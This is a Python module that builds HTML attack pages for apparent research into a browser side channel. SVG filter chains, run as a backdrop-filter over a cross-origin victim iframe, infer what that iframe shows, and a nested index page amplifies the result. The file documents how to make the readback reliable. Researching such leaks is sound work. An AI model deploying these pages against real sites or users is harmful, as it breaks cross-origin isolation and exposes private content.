"""
xo_page.py
==========
The attack pages, one implementation for all three models.

WHY BACKDROP AND NOT `filter:`. Chrome 150+ refuses to run `filter: url()` over cross-origin
content, so the compiled network runs as `backdrop-filter` on a layer painted OVER the target
rather than as `filter` on wrappers around it. The chain is a filter list on one layer; each
`url()` consumes the previous one's output.

WHAT THE TARGET IS. `payload_element(frame_src=...)` emits `<iframe class="ti">` pointed at a URL
on the victim origin (`origins.frame_url`), whose document is a single `<img>` and no script. The
attack document holds none of the target's pixels and cannot read them back -- `xo_proof` records
that per row. Passing `img_src` instead keeps a same-origin `<img>`, which is the control arm, not
a valid measurement.

TWO READBACK RULES, both measured, both easy to violate:

  * Capture the WHOLE layer and slice in Python. A clipped screenshot of a `backdrop-filter` layer
    cannot see the stack below it: on the face chain a 16x8 clip read MAE 1.80 against PyTorch
    where the same render read 0.086 from a full-frame capture (`_x1_backdrop_read.py`).
  * Never shrink the terminal filter's region. At 200x200 the decision is correct; at 32x32 it
    inverts stably.

The stage must also cover `gen.global_max_w/h` -- layers outside the viewport are not reliably
rasterized in headed Chrome, and an undersized one yields plausible half-amplitude numbers.
"""

CHAIN_JS = """
window.__show = function (src) {
    return new Promise((res, rej) => {
        const el = document.querySelector('.ti');
        const done = () => requestAnimationFrame(
            () => requestAnimationFrame(() => res(true)));
        el.onload = done;
        el.onerror = () => rej(new Error('payload load failed: ' + src));
        el.src = src + (src.indexOf('?') < 0 ? '?' : '&') + 't=' + Date.now();
    });
};
"""


def payload_element(*, img_src=None, frame_src=None, w, h):
    """The element the chain reads from.

    `frame_src` -- a victim-origin URL -- makes the target a genuine cross-origin `<iframe>`.
    `img_src` keeps a same-origin `<img>`: useful as the control arm, not a valid measurement.
    """
    if bool(img_src) == bool(frame_src):
        raise ValueError('pass exactly one of img_src / frame_src')
    if frame_src:
        return (f'<iframe class="ti" src="{frame_src}" scrolling="no" frameborder="0" '
                f'width="{w}" height="{h}"></iframe>')
    return f'<img class="ti" src="{img_src}">'


def build_backdrop_page(*, defs, chain_ids, payload, stage_w, stage_h, src_w, src_h,
                        title='xo backdrop'):
    """One page: payload at the origin, one backdrop layer carrying the whole chain over it."""
    chain = ' '.join(f'url(#{fid})' for fid in chain_ids)
    defs_js = defs.replace('\\', '\\\\').replace('`', '\\`')
    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><title>{title}</title><style>
 html,body{{margin:0;padding:0;background:#000;overflow:hidden}}
 #stage{{position:absolute;left:0;top:0;width:{stage_w}px;
   height:{stage_h}px}}
 .ti{{position:absolute;left:0;top:0;width:{src_w}px;
   height:{src_h}px;
   image-rendering:pixelated;display:block;border:none}}
 #lyr{{position:absolute;left:0;top:0;width:{stage_w}px;
   height:{stage_h}px;
   background:transparent;pointer-events:none;isolation:isolate;contain:layout paint;
   will-change:transform;
   -webkit-backdrop-filter:{chain};backdrop-filter:{chain}}}
</style></head><body>
<svg width="0" height="0" xmlns="http://www.w3.org/2000/svg"><defs id="runtime-defs"></defs></svg>
<div id="stage">
  {payload}
  <div id="lyr"></div>
</div>
<script>
const displayDpr = window.devicePixelRatio || 1;
const dpr = 1; // keep every SVG operation on the integer research grid
document.body.style.zoom = 1 / displayDpr;
document.getElementById('runtime-defs').innerHTML = `{defs_js}`;
{CHAIN_JS}
</script>
</body></html>
"""


def build_index_html(*, cnn_src, tile, title='xo index'):
    """The outer amplifier page: embeds `cnn.html` in a same-origin child frame.

    This is the paper's index.html -> cnn.html nesting. The network and the cross-origin victim
    frame both live inside `cnn.html`; index.html only embeds it. The terminal tile that cnn.html
    paints at its own (0,0) shows through this frame, so a screenshot of THIS page's top-left
    `tile`x`tile` reads the score composited through two frame boundaries. The gate is that the
    number is unchanged from the single-page arm -- the structure must not alter the computation.

    The child frame is positioned at the origin and sized to the tile; it is same-origin
    (attacker), so the driver can drive `window.__show` inside it and screenshot the parent.
    """
    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><title>{title}</title><style>
 html{{--dpr:1}} html,body{{margin:0;padding:0;background:#000;overflow:hidden}}
 #cnn{{position:absolute;left:0;top:0;width:calc({tile}px / var(--dpr));
   height:calc({tile}px / var(--dpr));
   border:none;display:block;pointer-events:none}}
</style></head><body>
<iframe id="cnn" src="{cnn_src}" scrolling="no"></iframe>
<script>document.documentElement.style.setProperty('--dpr', window.devicePixelRatio || 1);</script>
</body></html>
"""
